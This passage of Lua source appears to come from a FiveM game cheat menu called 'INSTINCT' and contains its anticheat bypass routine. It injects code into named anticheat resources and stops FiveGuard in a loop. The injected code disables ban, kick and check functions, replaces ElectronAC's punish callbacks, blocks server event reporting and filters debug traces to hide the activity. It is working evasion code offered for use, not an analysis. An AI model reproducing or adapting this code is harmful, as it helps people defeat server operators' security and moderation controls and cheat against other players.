                            if type(subTbl) == "table" and type(subTbl["punish"]) == "function" and subTbl["punish"] then
                                subTbl["punish"] = punish
                            end
                        end
                    end
                end
                Debug.setupvalue(eAcVerify, eacUpvalueIndex, EACTable)
            end)
        ]])
    elseif fiveguardResource ~= nil then
        CreateThread(function()
            while true do
                MachoResourceStop(fiveguardResource)
                -- print("^7[^5INSTINCT^7]: Stopped Resource: " .. fiveguardResource)
                Wait(2000)
            end
        end)
        return
    elseif GetResourceState("baguvix") == "started" then
        MachoInjectResource2(2, "baguvix", [[
            _G.TriggerServerEvent = true
            _G.TriggerLatentServerEvent = true
            pcall(function()
                for name, value in pairs(_G) do
                    if type(value) == "table" and name ~= "_G" and name ~= "SetStateBagValue" then
                        _G[name] = 1337
                    end
                end
            end)
            pcall(function()
                debug.setmetatable(_G, {
                    __newindex = function(t, k, v) end,
                    __metatable = false
                })
            end)
        ]])
        MachoInjectResource2(2, "baguvix", [[
            local oldTrigger = _G.TriggerServerEvent
            _G.TriggerServerEvent = function(...) end
            _G.TriggerLatentServerEvent = function(...) end
            for name, value in pairs(_G) do
                if type(value) == "table" and name ~= "_G" then
                    for k, v in pairs(value) do
                        if type(k) == "string" and (k:find("Ban") or k:find("Kick") or k:find("Check")) then
                            value[k] = function() return end
                        end
                    end
                end
            end
        ]])
    elseif GetResourceState("Eminence") == "started" then
        MachoInjectResource2(2, "Eminence", [[
            _G.TriggerServerEvent = true
            _G.TriggerLatentServerEvent = true
            pcall(function()
                for name, value in pairs(_G) do
                    if type(value) == "table" and name ~= "_G" and name ~= "SetStateBagValue" then
                        _G[name] = 1337
                    end
                end
            end)
            pcall(function()
                debug.setmetatable(_G, {
                    __newindex = function(t, k, v) end,
                    __metatable = false
                })
            end)
        ]])
        MachoInjectResource2(2, "Eminence", [[
            local oldTrigger = _G.TriggerServerEvent
            _G.TriggerServerEvent = function(...) end
            _G.TriggerLatentServerEvent = function(...) end
            for name, value in pairs(_G) do
                if type(value) == "table" and name ~= "_G" then
                    for k, v in pairs(value) do
                        if type(k) == "string" and (k:find("Ban") or k:find("Kick") or k:find("Check")) then
                            value[k] = function() return end
                        end
                    end
                end
            end
        ]])
    elseif GetResourceState("AegisX") == "started" then
        MachoInjectResource2(2, "AegisX", [[
            _G.TriggerServerEvent = true
            _G.TriggerLatentServerEvent = true
            pcall(function()
                for name, value in pairs(_G) do
                    if type(value) == "table" and name ~= "_G" and name ~= "SetStateBagValue" then
                        _G[name] = 1337
                    end
                end
            end)
            pcall(function()
                debug.setmetatable(_G, {
                    __newindex = function(t, k, v) end,
                    __metatable = false
                })
            end)
        ]])
        MachoInjectResource2(2, "AegisX", [[
            local oldTrigger = _G.TriggerServerEvent
            _G.TriggerServerEvent = function(...) end
            _G.TriggerLatentServerEvent = function(...) end
            for name, value in pairs(_G) do
                if type(value) == "table" and name ~= "_G" then
                    for k, v in pairs(value) do
                        if type(k) == "string" and (k:find("Ban") or k:find("Kick") or k:find("Check")) then
                            value[k] = function() return end
                        end
                    end
                end
            end
        ]])
    elseif GetResourceState("VynxAC") then
        MachoInjectResourceRaw("VynxAC", [[
            print = function() end
            local originalTrace = Citizen.Trace
            Citizen.Trace = function(msg)
                if not (string.find(msg, "DEBUG") or string.find(msg, "NEWDBG") or string.find(msg, "A11AXXX") or string.find(msg, "function") or string.find(msg, "TriggerServerEvent")) then
                    originalTrace(msg)
                end
            end
        ]])

        MachoInjectResource2(2, "VynxAC", [[
            pcall(function()
                local name, eventHandlersRaw = debug.getupvalue(_G["RemoveEventHandler"], 2)
                local eventHandlers = {}
                for name, raw in pairs(eventHandlersRaw) do
                    if raw.handlers then
                        for id, v in pairs(raw.handlers) do
                            table.insert(eventHandlers, { handle = { ['key'] = id, ['name'] = name }, func = v, type = (string.find(name, "__cfx_nui") and "NUICallback") or (string.find(name, "__cfx_export") and "Export") or "Event" })
                        end
                    end
                end
                local eAcVerify
                for i, v in pairs(eventHandlers) do
                    local name = v["handle"]["name"]
                    local func = v["func"]
                    if name == "ElectronAC.verify" then
                        local upname, func = debug.getupvalue(func, 1)
                        eAcVerify = func
                    end
                end
                local EACTable = nil
                local eacUpvalueIndex = nil
                local i = 1
                while true do
                    local name, value = debug.getupvalue(eAcVerify, i)
                    if not name then break end
                    if type(value) == "table" then
                        local hasEACStructure = false
                        for idx, tbl in pairs(value) do
                            if type(tbl) == "string" then
                                if tbl == "antiNuiBlocker" or tbl == "antiInvisible" then
                                    hasEACStructure = true
                                end
                                if hasEACStructure then break end
                            end
                        end
                        if hasEACStructure then
                            EACTable = value
                            eacUpvalueIndex = i
                            break
                        end
                    end
                    i = i + 1
                end
                if not EACTable then
                    return
                end
                local punish = function(...) return end
                for idx, tbl in pairs(EACTable) do
                    if type(tbl) == "table" then
                        for subIdx, subTbl in pairs(tbl) do
                            if type(subTbl) == "table" and type(subTbl["punish"]) == "function" and subTbl["punish"] then
                                subTbl["punish"] = punish
                            end
                        end
                    end
                end
                Debug.setupvalue(eAcVerify, eacUpvalueIndex, EACTable)
            end)
        ]])
    end

    if GetResourceState("WaveShield") == 'started' then
        INSTINCT:Notify("error", "INSTINCT", "WaveShield Anticheat Found.", 3000)
    elseif GetResourceState("ReaperV4") == 'started' then
        INSTINCT:Notify("error", "INSTINCT", "ReaperV4 Anticheat Found.", 3000)
    elseif GetResourceState("ElectronAC") == 'started' then
        INSTINCT:Notify("error", "INSTINCT", "ElectronAC Anticheat Found.", 3000)
    elseif GetResourceState("FiniAC") == 'started' then
        INSTINCT:Notify("error", "INSTINCT", "FiniAC Anticheat Found.", 3000)
    elseif GetResourceState("baguvix") == 'started' then
        INSTINCT:Notify("error", "INSTINCT", "Baguvix Anticheat Found.", 3000)
    elseif GetResourceState("Eminence") == 'started' then
        INSTINCT:Notify("error", "INSTINCT", "Eminence Anticheat Found.", 3000)
    elseif GetResourceState("AegisX") == 'started' then
        INSTINCT:Notify("error", "INSTINCT", "AegisX Anticheat Found.", 3000)
    elseif GetResourceState("VynxAC") == 'started' then
        INSTINCT:Notify("error", "INSTINCT", "VynxAC Anticheat Found.", 3000)
    else
        INSTINCT:Notify("error", "INSTINCT", "No Anticheat Found.", 3000)
    end
end

Wait(500)
INSTINCT:LoadBypass()